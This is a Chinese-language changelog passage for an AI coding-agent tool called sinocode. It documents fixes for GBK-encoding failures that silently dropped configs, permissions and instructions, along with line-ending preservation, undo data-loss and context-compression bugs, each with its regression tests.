- 新增 `test_checkpoint_diff_decodes_gbk_file`：真实 GBK 字节走「整体 diff」与
  「单文件 diff」两条生产路径，断言不再报错且类型正确；hex 基线 → 解码文本的行数
  统计按实际语义断言（+3 -1）。
- `cargo test -p sinocode-core --lib`：2443 passed / 0 failed。
- `cargo check --workspace --all-targets`、`cargo clippy --workspace --all-targets -- -D warnings`、
  `cargo fmt --all -- --check`、`pwsh ./scripts/check-wiring.ps1`（65 条契约 0 失败）、
  `cargo metadata --locked`、前端 `tsc --noEmit` 全部通过。

### 改进：REPL 启动横幅与 TUI 空态欢迎页改为「徽标 + 文案」并排布局

- REPL 启动横幅从「8 行徽标 + 边框 + 3 行文案上下堆叠（11+ 行）」改为左侧像素机器人、
  右侧名称/版本 + 双标语垂直居中的 8 行并排布局（`pixel_logo::ansi_banner`）；
  TUI 空态欢迎页同款排版（`tui_banner`），可信沙箱确认标题用 `compact_icon`。
- **修复 REPL 提示符光标错位**：rustyline 14 Windows 控制台后端按裸 unicode-width
  计算提示符宽度（不剥 ANSI），预烘焙青色转义会让光标右移 9 列出现删不掉的「幽灵空格」。
  着色改由 `SlashCommandCompleter::highlight_prompt` 渲染时注入，传给 readline 的
  提示符恒为纯文本；非 TTY / NO_COLOR 天然退化。
- 新增 `welcome_splash_shows_pixel_logo_beside_brand_text` 等渲染回归；
  `cargo test -p sinocode-cli`：548 passed / 0 failed。

### 修复：GBK 编码的 `SINOCODE.md` / `CLAUDE.md` 项目指令被静默丢弃

**现象**：项目指令（`~/.sinocode/SINOCODE.md`、项目级 `SINOCODE.md` / `CLAUDE.md`、
`SINOCODE.local.md`，以及它们 `@import` 引用的规则文件）都是用中文手写的 Markdown，
中文 Windows 编辑器常存成 GBK。`context/instructions.rs` 里 5 处读取点全部用
`read_to_string`，解码失败时上游 `if let Ok(...)` 直接跳过：用户写的项目指令等于不存在，
且没有任何提示。

**修复**：新增 `read_instructions_text`（`std::fs::read` + `sinocode_tools::decode_output`，
与 `read_file` 工具口径一致），替换全局 / 项目 / 子目录 / 本地覆盖 / `@import` 全部 5 处读取点。

**验证**：
- 新增 `test_load_project_instructions_decodes_gbk`：用 GBK 字节构造 `SINOCODE.md`
  与被 `@import` 的 `rules.md`，断言正文与引用内容都被解码、ASCII 部分保留。
- `cargo test -p sinocode-core`：2442 passed / 0 failed（含新增用例）。
- `cargo fmt --all -- --check`、`cargo clippy -p sinocode-core --all-targets -- -D warnings`、
  `pwsh ./scripts/check-wiring.ps1`（65 条契约 0 失败、零引用 29 = 基线 29）、
  `cargo metadata --locked` 全部通过。

### 修复：`@file:` / `@folder:` 引用读不到 GBK 编码的用户文件

**现象**：上下文引用（`@file:` / `@folder:` / `@symbol:` / `@docs:`）读取的都是**用户自己的文件**，
中文 Windows 编辑器常把带中文的文件存成 GBK。`context_reference.rs` 里 `expand_file`、
`expand_symbol`、`expand_docs`、`expand_folder` 全部用 `read_to_string`：解码失败时
文件引用直接返回「读取文件失败」，符号/文档引用被静默跳过，目录引用在块里写「读取失败」，
用户看不到自己引用的内容。

**修复**：`crates/sinocode-core/src/context_reference.rs` 新增 `read_text_file`（`fs::read` +
`sinocode_tools::decode_output`，与 `read_file` 工具口径一致），替换全部 4 处读取点；
`expand_file` 的异步路径改为 `tokio::fs::read` 后解码。

**验证**：
- 新增 `test_expand_file_reference_decodes_gbk`、`test_expand_folder_reference_decodes_gbk`，
  用真实 GBK 字节（「你好世界」）断言引用可读出且不含「读取失败」。
- `cargo test -p sinocode-core --lib context_reference`：39 passed。
- `cargo clippy -p sinocode-core --all-targets -- -D warnings`：通过。

### 修复：GBK 编码的 `SKILL.md` 与子代理文件被整份丢弃

**现象**：技能与子代理都是用户手写的 Markdown（`~/.sinocode/skills/<name>/SKILL.md`、
`.sinocode/agents/<name>.md`）。中文 Windows 编辑器常把它们存成 GBK，而
`SkillContent::load` / `CustomAgent::from_file` 都用 `std::fs::read_to_string`：
解码失败被当成「读失败」，技能与子代理被静默丢弃，界面上只剩「没有可用技能」。

**修复**：
- `crates/sinocode-plugins/src/skills.rs`：`SkillContent::load` 改为读字节 +
  `sinocode_tools::decode_output` 多编码解码（与 `read_file`、`compat.rs` 口径一致）。
- `crates/sinocode-plugins/src/subagents.rs`：`CustomAgent::from_file` 同样改为读字节再解码。

**验证**：新增 `test_skill_content_load_decodes_gbk_skill_md`、
`test_custom_agent_from_file_decodes_gbk`（用硬编码 GBK 字节，不引入新依赖），
`cargo test -p sinocode-plugins --lib` 285 passed / 0 failed。

### 修复：GBK 编码的既有文件让「文件变动」统计失真（会话基线读不出、diff 报错）

**现象**：`/changes` 与任务完成总结里的「文件变动」依赖检查点会话基线（写操作前同步
捕获的原文）。GBK 文件在两处都走 `read_to_string`：

- `capture_session_baseline` 的 `.ok()` 把解码失败吞成 `None`，基线内容丢失，整份文件
  被当成「新增」统计；
- `diff_with_session_baseline` 读当前内容时直接返回
  `stream did not contain valid UTF-8`，文件 diff 整体拿不到。

**修复**（`crates/sinocode-core/src/checkpoint.rs`）：
- 两处都改为读字节再 `sinocode_tools::decode_output` 多编码解码，与 `read_file` 工具口径一致。
- 新增 `test_session_baseline_decodes_gbk_file`：用真实 GBK 字节断言基线内容被正确解码、
  且 diff 统计为「改 1 行」而不是「整份新增」。

**验证**：`cargo test -p sinocode-core --lib checkpoint::tests` 40 passed。

### 修复：GBK 编码的 `.mcp.json` 让 `/mcp add` 清空已有服务器

**现象**：项目 `.mcp.json` 里写了中文备注（中文 Windows 编辑器常存成 GBK）时，
`/mcp add <name> <cmd>` 与 `/mcp remove <name>` 都用 `std::fs::read_to_string` 读取配置，
GBK 解码失败被当成「配置文件不存在」，于是按空配置继续执行：`/mcp add` 写回时把
**用户原有的全部 MCP 服务器清空**，只留下新加的那一个。

**根因**：与 `repl/setup.rs` 启动阶段的 5 处读取是同一类缺陷——解码失败被当成「文件不存在」。
启动路径早已改走 `read_config_text`，但 `/mcp` 斜杠命令的两处读取漏了。

**修复**（`crates/sinocode-cli/src/slash/handlers.rs`）：
- `/mcp add`、`/mcp remove` 统一改用 `crate::repl::setup::read_config_text`
  （先读字节，再按 UTF-8 / GBK 等多编码解码），与启动阶段、`read_file` 工具口径一致。
- `read_config_text` 提升为 `pub(crate)` 以便斜杠命令复用，避免再出现第二套读盘实现。
- 新增 `slash::handlers::mcp_config_encoding_tests`：用真实 GBK 字节构造 `.mcp.json`，
  断言解码后既有服务器与中文备注都完整保留（同时断言 `read_to_string` 在该样本上确实失败，
  确保测到的是真实缺陷而非假阳性）。

**验证**：`cargo test -p sinocode-cli --bin sinocode mcp_config_encoding_tests` 通过；
`cargo fmt --check`、`cargo clippy -p sinocode-cli --all-targets -- -D warnings` 通过。

### 修复：GBK 编码的 `approval_rules.json` 让「始终允许」规则静默失效，保存时还会清空其他项目

**现象**：`~/.sinocode/approval_rules.json` 由用户手工编辑（中文 Windows 编辑器常存成
GBK）。`PermissionManager::load_persistent_rules` 用 `std::fs::read_to_string` 读取，
GBK 时整份失败并只打一条 warn，用户之前批准的「始终允许」规则**全部失效**，每次都要
重新审批。同一路径的 `save_persistent_rules` 也把「读失败」当空规则集，写回时把**其他
项目**的规则静默清空（数据丢失）。

**根因**：与 `config.toml` / `.gitignore` / `compat.rs` / `permission_io.rs` / CLI MCP
配置同一类缺陷——解码失败被当成「文件不存在」。

**修复**（`crates/sinocode-sandbox/src/permission.rs`）：
- 新增 `read_rules_text`：`std::fs::read` 后剥 UTF-8 BOM，先试 UTF-8，再按 GBK 解码；
  只有 `NotFound` 返回 `Ok(None)`，其余读取失败返回 `Err`，与「没有规则」区分开。
- `save_persistent_rules_to` 在文件存在但**读不出或解析失败**时**直接不写回**并 warn，
  避免清空其他项目的规则。
- `rules_file_path` 支持 `SINOCODE_HOME` 覆盖，与 `approval_queue` 同一约定，便于测试
  真实读写路径。
- `Cargo.toml` 增加 `encoding_rs` 依赖（workspace 内已有，不新增第三方来源）。

**验证**：
- 新增 4 条回归：GBK 规则能被解码加载、UTF-8 BOM 规则能被读取、保存时能合并 GBK 文件中
  其他项目规则、文件不可解析时保存不覆盖。
- `cargo test -p sinocode-sandbox`：96 passed / 0 failed；`cargo fmt --check`、
  `cargo clippy -p sinocode-sandbox --all-targets -- -D warnings` 均通过。

### 修复：重装内置插件时 GBK 编码的 `mcp/servers.json` 导致密钥丢失

**现象**：`sinocode-plugins` 内置目录插件（Tavily / OpenViking 等）重装时会从旧的
`mcp/servers.json` 按 `secret_pointer` 保留用户已填的密钥。用户在 `servers.json`
里加中文说明后，中文 Windows 编辑器把它存成 GBK，`preserve_secrets` 的
`std::fs::read_to_string` 直接失败并 `return Ok(())`，于是**旧密钥被静默丢弃**，
重装后必须重新填写 API Key。

**根因**：解码失败被当成「文件不存在」，与此前 `config.toml` / `.gitignore` /
`compat.rs` / 权限配置的修复属同一类缺陷。

**修复**：`crates/sinocode-plugins/src/catalog.rs` 的 `preserve_secrets` 改为
`std::fs::read` + `sinocode_tools::decode_output`，与 `read_file` 工具的多编码口径一致
（UTF-8 / GBK / Shift_JIS / Big5 / EUC-KR 依次尝试）。

**验证**：
- 新增 `reinstall_preserves_secret_from_gbk_servers_json`：写入真实 GBK 字节的
  `mcp/servers.json`（含中文说明），重装后断言 `params["api_key"]` 仍为旧值。
  修复前该用例失败（`缺少必填参数: Tavily API Key`），修复后通过。
- `cargo test -p sinocode-plugins`：283 passed / 0 failed；`cargo clippy
  -p sinocode-plugins --all-targets -- -D warnings` 与 `cargo fmt --all -- --check` 均通过。

### 修复：GBK 编码的项目指令 / Claude 兼容配置被静默丢弃

**现象**：`SINOCODE.md` / `CLAUDE.md` 里写中文说明（中文 Windows 编辑器常存成 GBK）
后，**项目指令完全不生效**；`.claude/settings.json`、`rules/*.md`、`hooks/hooks.json`、
`.mcp.json` 同样是 GBK 时被整份跳过——兼容层什么都不加载，且没有任何提示。

**根因**：`crates/sinocode-plugins/src/compat.rs` 的 16 处读取都走
`tokio::fs::read_to_string`，非 UTF-8 直接报 `stream did not contain valid UTF-8`；
调用点普遍写成 `.ok()` / `match ... else` 把它当作「文件不存在」，于是配置与项目
指令静默消失。与此前修过的 `config.toml` / `.gitignore` / `rule://` / MCP 配置是同一类
缺陷：**解码失败被当成「文件不存在」**。

**修复**：16 处收敛到单一 `read_text_file()`（`tokio::fs::read` +
`sinocode_tools::decode_output`，UTF-8 → GBK → Shift_JIS → Big5 同一阶梯，与
`read_file` 工具口径一致）。I/O 错误仍以 `Err` 返回，保留调用方对「读失败」的既有分支。

**验证**：
- 新增 `test_gbk_project_instructions_are_decoded_not_dropped`：用真实 GBK 字节写
  `CLAUDE.md`，断言 `load_project_instructions` 返回中文正文而非空。
- 新增 `test_gbk_settings_json_is_decoded`：GBK 的 `.claude/settings.json` 解码后仍是
  合法 JSON，`model` 等字段完整。
- `cargo test -p sinocode-plugins compat::`：28 passed / 0 failed；crate 全量 282 passed；
  `cargo fmt --all -- --check` 与 `cargo clippy -p sinocode-plugins --all-targets -D warnings` 均 0。

### 修复：GBK 编码的 MCP 配置导致服务器被静默丢弃

**现象**：`.mcp.json` / `.sinocode/mcp.json` / 用户级 `mcp_servers.json` 里写了中文
服务器名或中文备注（中文 Windows 编辑器默认按 GBK 保存）后，CLI 启动时这些 MCP
服务器**完全不加载**，且没有任何提示。项目级、用户级、插件包三处配置同时失效。

**根因**：`repl/setup.rs` 的 5 处配置读取用 `fs::read_to_string`，非 UTF-8 直接返回
`IoError("stream did not contain valid UTF-8")`；而调用点一律把「读失败」当作
「用户未配置」并直接 `return`。与同批修复的 `config.toml` / `.gitignore` / `rule://`
是同一类缺陷：**解码失败被当成「文件不存在」**。

**修复**：5 处收敛到单一 `read_config_text()`（`fs::read` + `sinocode_tools::decode_output`，
UTF-8 → GBK → Shift_JIS → Big5 同一阶梯，与 `read_file` 工具口径一致），失败时仍返回
`Err` 以便调用方区分「未配置」与「配置损坏」。

**验证**：
- 新增 `read_config_text_decodes_gbk_mcp_config`：用真实 GBK 字节构造
  `{"servers":[{"name":"本地服务",...}]}`，断言解码后是合法 JSON 且中文名完整。
- 新增 `read_config_text_reports_missing_file`：文件不存在仍返回 `Err`，
  锁住「未配置 / 配置损坏」的区分语义。
- `cargo test -p sinocode-cli --bin sinocode repl::setup::tests`：2 passed / 0 failed。

### 修复：GBK 编码的 `config.toml` 导致整份配置来源被静默跳过

**现象**：中文 Windows 编辑器常把带中文注释的 `config.toml` 存成 GBK。此时
`~/.sinocode/config.toml` 与项目级 `.sinocode/config.toml` 读取直接失败，
`merge_file_into` 只打一条 `warn!` 就跳过**整个配置来源**——用户写的
`default_model`、`providers`、`api_keys` 全部不生效，启动后表现成「配置没保存」。
`--config <path>` 显式指定的路径同样失败。

**根因**：`read_toml_value` 与 `SinoCodeConfig::load_from_file` 都用 `fs::read_to_string`，
非 UTF-8 直接返回 `IoError("stream did not contain valid UTF-8")`。与同批修复的
`undo` / `rule://` / 权限配置 / diff 预览 / `.gitignore` 是同一类缺陷：
**解码失败被当成「文件不存在」或「没有内容」**。

**修复**：两处改为 `fs::read` + `sinocode_tools::decode_output`（UTF-8 → GBK →
Shift_JIS → Big5 同一套阶梯，与 `read_file` 共用）。解析失败时的 `*.toml.corrupt-<ts>`
备份改存**原始字节**，避免把用户文件的编码在备份里改掉。

**验证**：
- 新增 `test_read_toml_value_decodes_gbk_config`：GBK 中文注释 + `default_model`，
  断言配置项可读出。
- **修复前实测该用例失败**（`IoError("stream did not contain valid UTF-8")`），
  确认是真实缺陷；修复后通过。
- `cargo test -p sinocode-core --lib config::`：79 passed / 0 failed。

### 修复：GBK 编码的 `.gitignore` 导致忽略规则全部静默失效

**现象**：项目 `.gitignore` 里只要出现一行中文注释（中文 Windows 编辑器默认按 GBK
保存），`search_files` / `grep` / `list_directory` 就**完全不再尊重**该文件里的任何规则，
用户明确忽略的 `node_modules`、构建产物、日志目录都会被重新扫进来。用户无从察觉。

**根因**：`GitignoreMatcher::load_from_project` 用 `std::fs::read_to_string`，GBK 解码
失败直接走 `if let Ok(...)` 的 else 分支——`rules` 保持为空，函数照常返回一个「零规则」
匹配器。与同批的 `undo` / `rule://` / 权限配置 / diff 预览是同一类缺陷：
**解码失败被当成「没有规则」**。

**修复**：改为 `std::fs::read` + `crate::decode_output`，与 `read_file` 共用同一套解码
阶梯（UTF-8 → GBK → Shift_JIS → Big5）。文件不存在时仍得到空匹配器，语义不变。

**验证**：
- 新增 `test_matcher_loads_gbk_gitignore`：`.gitignore` 含 GBK 中文注释行 + `*.log` +
  `build/`，断言 `rule_count() == 2` 且两类路径都被正确忽略。
- **修复前实测该用例失败**（`rule_count()` 为 0），确认是真实缺陷。
- `cargo test -p sinocode-tools --lib gitignore`：9 passed / 0 failed。

### 修复：`write_file` 审批预览把 GBK 既有文件误显示为「新文件」

**现象**：CLI 审批 `write_file` 时，若目标文件已存在且是 GBK 编码，预览显示
「新文件 N 行」而不是「N 行新增 / M 行删除」——用户在被要求确认**覆盖已有文件**时
看不到任何将被替换的内容，审批形同虚设。

**根因**：`diff_preview::read_file_content` 用 `std::fs::read_to_string`，GBK 文件
解码失败返回 `None`；`render_write_diff` 把 `None` 与「文件不存在」视为同一件事，
走「新文件」分支。与同批发现的 `undo` / `rule://` / 权限配置是同一类缺陷：
**解码失败被当成「不存在」**。

**修复**：`read_file_content` 改为 `std::fs::read` + `sinocode_tools::decode_output`，
与 `read_file` 工具共用同一套解码阶梯（UTF-8 → GBK → Shift_JIS → Big5）。
文件确实不存在时仍返回 `None`，新文件预览语义不变。

**验证**：
- 新增 `test_read_file_content_decodes_gbk_existing_file`：GBK「你好」写入临时文件，
  断言读出 `你好`，且端到端预览含「1 行新增」「1 行删除」、**不含**「新文件」。
- **修复前实测该用例失败**于 `read_file_content(...).expect(...)`，确认是真实缺陷。
- `cargo test -p sinocode-cli --bin sinocode`：545 passed / 0 failed。

### 修复：GBK 编码的权限配置导致 `deny` 规则静默失效（安全降级）

**现象**：`permissions.json` / 项目级 `.claude|.sinocode/settings.json` 若以 GBK 保存
（中文 Windows 编辑器默认编码），其中配置的 `deny` 规则**一条都不生效**，且无任何提示。

**根因**：`permission_io::load_user_permission_rules` 与 `merge_settings_permissions`
都用 `std::fs::read_to_string`，非 UTF-8 直接 `Err`；两处都是
`let Ok(..) else { return default / continue }`，把「解码失败」与「文件不存在」
当成同一件事静默吞掉。JSON 规范要求 UTF-8，但实机上 GBK 存档很常见，
失效方向又是**放宽**而非收紧，属安全降级。

**修复**：两处均改为 `std::fs::read` + `crate::decode_output`（UTF-8 → GBK →
Shift_JIS → Big5 的同一套解码阶梯，与 `read_file` 主路径一致）。文件不存在、
JSON 非法时的降级行为保持不变。

**验证**：
- 新增 `gbk_encoded_permissions_are_not_silently_dropped`：把
  `{"deny":["write_file"],"note":"危险操作"}` 以 GBK 字节写入 `permissions.json`，
  断言 `deny` 仍含 `write_file`。
- **修复前实测该用例失败**（`left: []`，规则被丢弃），修复后通过。
- `cargo test -p sinocode-tools --lib`：747 passed / 0 failed；
  `cargo clippy --workspace --all-targets -- -D warnings` 零告警。

### 修复：`rule://` 读不到 GBK 编码的规则文件

**现象**：规则文件写成 GBK（中文 Windows 编辑器默认）时，`read_file("rule://<name>")`
直接失败：`读取规则文件失败: stream did not contain valid UTF-8`。中文规则一个字都读不到。

**根因**：`uri_resolver::resolve_rule` 用 `tokio::fs::read_to_string` 读规则文件，
而非 UTF-8 直接报错；而同一 `read_file` 工具的主路径早已改成「读字节 + `decode_output`」
（支持 UTF-8 / GBK / Shift_JIS / Big5）。同一工具的两条读取路径编码能力不一致。

**修复**：`resolve_rule` 改为 `tokio::fs::read` + `crate::decode_output`，与主路径共用
同一套解码阶梯；读取失败的错误文案保持不变。

**验证**：
- 新增 `test_read_rule_uri_decodes_gbk`：GBK「你好」写入 `.sinocode/rules/gbk.md`，
  断言 `rule://gbk` 能读出「你好」。
- **修复前实测该用例失败**（`stream did not contain valid UTF-8`），修复后通过，
  确认断言拦的是真实缺陷而非空跑。
- `cargo test -p sinocode-tools --lib`：746 passed / 0 failed。

### 修复：撤销 `write_file` 会删除 GBK 既有文件（数据丢失）

**现象**：GBK 编码的既有文件被 `write_file` 覆盖后执行 `/undo`，工具回报
「已撤销 write_file: xxx (删除新创建的文件)」并**真的把用户原有文件删掉**。
这是数据丢失级缺陷，比同批发现的编码保真问题更严重。

**根因**：`read_file_for_undo` 用 `tokio::fs::read_to_string` 取撤销快照，
GBK 字节解码失败返回 `None`——与「文件原本不存在」完全无法区分。
`UndoAction::WriteFile { original_content: None }` 于是走「删除新创建的文件」分支。
BOM 场景反而正常（BOM 是合法 UTF-8），所以旧测试全绿也没发现。

**修复**：
- `UndoAction::WriteFile.original_content: Option<String>` → `original_bytes: Option<Vec<u8>>`，
  快照改存**原始字节**（`tokio::fs::read`）。恢复时原样写回，编码/BOM/EOL 全部保真，
  且走 `atomic_write_file` 而非裸 `fs::write`。
- `edit_file` 的 undo/redo 两侧改用新增的 `read_decoded_for_undo` /
  `write_encoded_for_undo`，与编辑链路共用同一套编码 API。此前两侧都是
  `read_to_string` + 裸 `fs::write`：GBK 文件直接报「读取文件失败」，
  撤销/重做对非 UTF-8 文件完全不可用；带 BOM 的文件重做会丢 BOM。

**实测证据**（临时探针跑真实 `write_file` + `undo_last`）：

| 场景 | 修复前 | 修复后 |
|---|---|---|
| GBK「你好」+ CRLF 被覆盖后 undo | 文件被删除，字节 `[]` ❌ | 文件仍在，字节 `[C4 E3 BA C3 0D 0A]` 与原文件逐字节一致 ✅ |
| BOM 文件 edit 后 undo | BOM 保留（本就正常） | 不变 ✅ |
| BOM 文件 write 后 undo | BOM 保留 | 不变 ✅ |

**验证**：
- 新增 3 条回归测试：`test_undo_write_file_restores_gbk_bytes_without_deleting`
  （断言不走删除分支 + 文件存在 + 逐字节相等）、`test_undo_write_file_restores_bom`、
  `test_undo_redo_edit_file_preserves_gbk`（undo 回原字节、redo 仍是合法 GBK）。
- **负向实证**：把 `read_file_for_undo` 临时退回 `read_to_string` 语义后，
  防误删用例精确失败于 `part2.rs:1254`（「GBK 既有文件被撤销误删」），
  确认断言真能拦下缺陷而非假通过；恢复修复后 11/11 通过。
- `cargo test -p sinocode-tools --lib undo`：11 passed / 0 failed。

### 修复：`write_file` 覆盖既有文件时静默丢弃 BOM / 把 GBK 转成 UTF-8

**现象**：`write_file` 直接写 `content.as_bytes()`，完全不看目标文件原有编码。
带 UTF-8 BOM 的文件被覆盖后 BOM 消失；GBK 文件被写成 UTF-8 字节，原编辑器/编译器
再按 GBK 打开即乱码。`edit_file` 早已通过 H2 编码对称修复保真，`write_file` 漏了这条路径。

实测（临时探针跑真实 `write_file`）：

| 原文 | 修复前 | 修复后 |
|---|---|---|
| `EF BB BF` + `a\n` | BOM 丢失 → `a\nB\n` | BOM 保留 ✅ |
| GBK「你好」+ CRLF | UTF-8 字节，按 GBK 解码为「浣犲ソ涓栫晫」❌ | 仍是合法 GBK，解码回「你好世界」✅ |
| 新建文件 | UTF-8 无 BOM | 不变 ✅ |

**根因**：`read_previous_content_for_diff` 只为 diff 展示读旧内容，且用
`read_to_string`（非 UTF-8 直接失败退化为空串），编码信息从未参与写回决策。

**改动**：该函数改为 `read_previous_for_write`，返回 `(旧文本, FileEncoding, has_bom)`，
与 diff 展示共用一次读取；写回改走 `encode_with_encoding(content, encoding, has_bom)`。
不存在/不可读/超大文件仍按「新文件」处理（UTF-8 无 BOM）——超大文件不做编码探测是
有意的：无法可靠判定原编码时宁可保持既有行为，也不猜一个 Legacy 编码把整份文件写坏。

**边界（有意不改）**：`write_file` 是全文覆盖语义，EOL 一律按模型给的 `content` 原样写入，
不做多数派推断——与 `edit_file` 的局部替换语义不同，实测确认纯 CRLF/LF/混合三种输入
均按 content 落盘，符合工具契约。

**验证**：
- 新增 `test_write_file_preserves_utf8_bom`、`test_write_file_new_file_has_no_bom`、
  `test_write_file_preserves_gbk_encoding`（Windows）。
- `cargo test -p sinocode-tools --lib write_file`：15 passed / 0 failed。
- 新增压测用例 D9 `deep-write-preserves-bom`，压测集扩到 15 个并 15/15 通过。
  为此给 `FileExpectation` 增加字节级 `has_bom` 断言（`content_equals` 走
  `read_to_string`，BOM 会被当普通字符 U+FEFF 读进来，无法干净表达该期望）。
  **负向实证**：临时把写回改回 `content.as_bytes()`，D9 精确报
  「期望 UTF-8 BOM true，实际 false」；恢复后回到 PASS。

### 修复：单行改多行时新换行被文件多数派污染（混合换行文件）

**现象**：混合换行文件里把一行拆成两行（`old_str` 不含换行、`new_str` 含换行）时，
新插入的换行按**全文件多数派**决定，与目标行所在段落不一致，等于在段落内部
制造新的混排。实测 5 组输入中 3 组出现该问题：

| 原文 | 旧结果 | 期望 |
|---|---|---|
| `a\r\nb\r\nx\nc\r\n` | `…x1\r\nx2\n…` | `…x1\nx2\n…` |
| `a\nb\nx\r\nc\n` | `…x1\nx2\r\n…` | `…x1\r\nx2\r\n…` |
| `a\r\nb\r\nx`（末行无换行） | `…x1\r\nx2` | 沿用上一行风格 |

纯 LF / 纯 CRLF 文件行为正确，故此前未被发现。

**根因**：`span_prefers_crlf` 的第三分支（命中区间不含换行）直接返回全文件多数派
`fallback_crlf`，完全没有参考目标行自身的行尾。

**修复**（`crates/sinocode-tools/src/executor/write_edit.rs`）：第三分支改为三级判定——
先看**所在行的行尾**（`line_eol_after`），末行无结尾换行时看**上一行行尾**
（`line_eol_before`），两者都没有（单行且无换行的文件）才回落文件多数派。
前两个分支（区间含 CRLF / 只含 LF）语义不变。

**验证**：
- 新增 `test_edit_file_single_line_span_uses_own_line_eol`：CRLF 多数派 + LF 目标行、
  LF 多数派 + CRLF 目标行两个方向都断言按目标行 EOL 插入。
- 新增 `test_edit_file_last_line_without_eol_uses_previous_line_eol`（末行无换行沿用上一行）、
  `test_edit_file_single_line_file_falls_back_to_majority`（无任何行尾线索才回落）。
- 原 `test_edit_file_single_line_span_falls_back_to_file_majority_eol` 锁的是旧的错误
  行为，已按新语义重写（不是放宽断言）。
- 新增压测用例 D8 `deep-single-line-split-eol`，压测集扩到 14 个并 **14/14 通过**。
- `cargo test -p sinocode-tools --lib` 739 passed / 0 failed；既有混合换行/CRLF 保真用例未回归。

### 重构：GUI diff 统计抽取为可测模块

`computeDiffStats` / `longestCommonSubsequenceLength` 原内联在 2179 行的
`gui/src/components/Editor.tsx` 里、零测试覆盖。抽到 `gui/src/utils/diffStats.ts`
（逻辑逐字保留，含 >4000 行集合差集回退分支），新增 12 条用例覆盖 CRLF→LF 免疫、
混合换行只改一行、混排风格互换、孤立 CR、超大文件回退分支等。
前端 38 文件 / 488 passed，e2e 5 passed。

### 修复：压测 D4 暴露的 `edit_file` start_line 消歧死循环

**现象**：同一行代码在相邻两个函数里重复出现（如两处 `println!("x");` 相隔 3 行）时，
即使 `start_line` 精确指向其中一处，`edit_file` 仍报「不唯一」，且错误信息继续建议
「传 start_line 消歧」——该建议本身无效，模型会在同一个报错上反复重试直到被 Doom Loop
拦截，任务无法推进（`crates/sinocode-evals` 压测用例 D4 实证）。

**根因**：`select_spans_for_request` 要求「`start_line` ±5 行窗口内恰好一处」。两处匹配
相隔小于窗口宽度时，窗口恒含两处，`start_line` 再精确也无解；报错文案却把
`start_line` 列为可行手段，形成自相矛盾的指引。

**修复**（`crates/sinocode-tools/src/executor/write_edit.rs:570`）：窗口内改为取
**距离 `start_line` 唯一最近**的一处；距离并列时仍报错（不猜位置，避免改错区域），
并在错误信息里点明「其中 N 处与 start_line 距离相同」以及可用手段。`replace_all`
与「窗口内 0 处」两个既有分支语义不变。

**验证**：
- 新增 `test_edit_file_start_line_disambiguates_adjacent_duplicates`：相邻重复片段用
  `start_line` 精确命中且只改目标行；等距并列时报错且不写盘。
- 既有 `test_edit_file_fuzzy_multiple_start_line_disambiguation` 四条断言全部保持通过
  （窗口外消歧、窗口内 0 处提示文案未变）。
- 压测集全部通过（`cargo run -p sinocode-evals --example run_stress`；当时 12 个，
  后续补充 D7 后为 13 个，见下条混合换行修复），
  `cargo test -p sinocode-evals --test harness` 6/6 通过。

**顺带**：`stress_tasks.rs` 移除未使用导入；零引用基线经人工核实后移除
`crates/sinocode-evals/src/lib.rs::tasks`（该模块已被 `stress_tasks` 真实调用）。

### 修复：混合换行文件编辑时少数派 EOL 段落被统一

**现象**：混合换行文件（CRLF 与 LF 并存，Windows 上被不同工具写过的文件很常见）
里编辑 LF 段落时，该段落的换行会被改写成全文件多数派的 CRLF——「只改一行」的编辑
凭空制造整段 diff，同段其余行也被污染（`crates/sinocode-evals` 压测用例 D6 实证）。

**根因**：`execute_edit_file` 用**全文件**的 `crlf_count >= lf_total - crlf_count` 选 EOL，
再对整段替换文本统一 `adapt_eol`；匹配侧也只按这一种口径生成针头。段落自身的换行
倾向完全没有参与判定。

**修复**（`crates/sinocode-tools/src/executor/write_edit.rs`）：
- 新增 `span_prefers_crlf`：命中区间含 CRLF → 按 CRLF 写回，只含 LF → 按 LF 写回，
  区间内没有换行（单行编辑）才回落到全文件多数派。
- `find_edit_matches` 在多数派口径打不中时，再试一次相反口径，避免混合换行文件的
  少数派段落只能落到 NFKC 模糊层、被整段标成「容错匹配」。

**验证**：
- 新增 `test_edit_file_preserves_mixed_eol_segment`：CRLF/LF 各 2 处的文件里改 LF 段落，
  断言 LF 段落仍是 LF、CRLF 段落仍是 CRLF。
- 新增反方向 `test_edit_file_preserves_mixed_eol_crlf_segment_under_lf_majority`：
  LF 占多数时改 CRLF 段落，写回仍为 CRLF。
- 新增批量 `test_edit_file_batch_preserves_each_span_eol`：同一次 `edits[]` 里改 LF 与
  CRLF 两段，各自按区间换行写回（锁住批量分支不共用全文件口径）。
- 新增 `test_edit_file_single_line_span_falls_back_to_file_majority_eol`：区间不含换行时，
  新插入的换行回落文件多数派（锁住第三分支）。
- 新增压测用例 D6 `deep-mixed-eol-segment` 与 D7 `deep-mixed-eol-batch`，
  压测集扩到 13 个用例并 13/13 通过。
- `cargo test -p sinocode-tools --lib` 736 passed / 0 failed，既有 CRLF 保真用例未回归。

## [1.0.590] — 2026-11-21

### 修复：代码压测发现的 14 项正确性缺陷 + TUI/REPL 完成总结 + 压测集

本版本合并两轮代码压力测试产出与并发会话改动，覆盖压缩/会话/路由/MCP/TUI 多个子系统。

**压测修复（14 项，逐项附回归测试）**
- **上下文压缩（CRITICAL）**：LLM 压缩失败 `Ok(false)` 时用未重建的 builder 结果覆盖
  `self.messages`，导致自上次压缩以来全部对话与工具结果不可恢复丢失；改为不动历史、
  走规则压缩降级（含负向实证）。多悬空 ToolResult 的 tool_use 分散在不同 assistant 时
  cutoff 回退误判已修；2KB–3KB 工具输出软裁剪头尾重叠/内容重复/「0 字节省略」误报已修。
- **会话与消息 id**：meta 导入丢条目 id 回填、分支消息 id 重派生撞车、压缩 id 继承忽略
  tool_calls/图片块、删除 assistant 占位符清空 tool_calls 造成孤儿 tool 结果，均修复；
  `promote_to_session_summary` 对畸形 XML 标签不再 panic。
- **模型路由**：`supports_images` 改为与实际路由同口径，不再被「来者不拒」provider 劫持；
  坏值自愈改为按名称排序取认领者，消除跨进程路由漂移。
- **工具结果折叠**：CLI trajectory 审计改在钩子折叠后记录，杜绝脱敏后密钥残留审计流。
- **MCP stdio**：修复取消请求时 router 中 oneshot 永久泄漏；修复 register 与 EOF
  mark_closed 的 TOCTOU 竞态（曾可导致请求空等 300s）。
- **LLM 摘要用户意图保真**：预算不足时改为优先保留最近消息，修正此前反而丢弃最新消息
  却标注「更早消息」的反向错误。

**并发会话改动（一起提交）**
- TUI/REPL 任务完成总结：共享轮次度量、总结内容契约与标记渲染，补齐 `chat_doc`/
  `engine_adapter` 展示与测试。
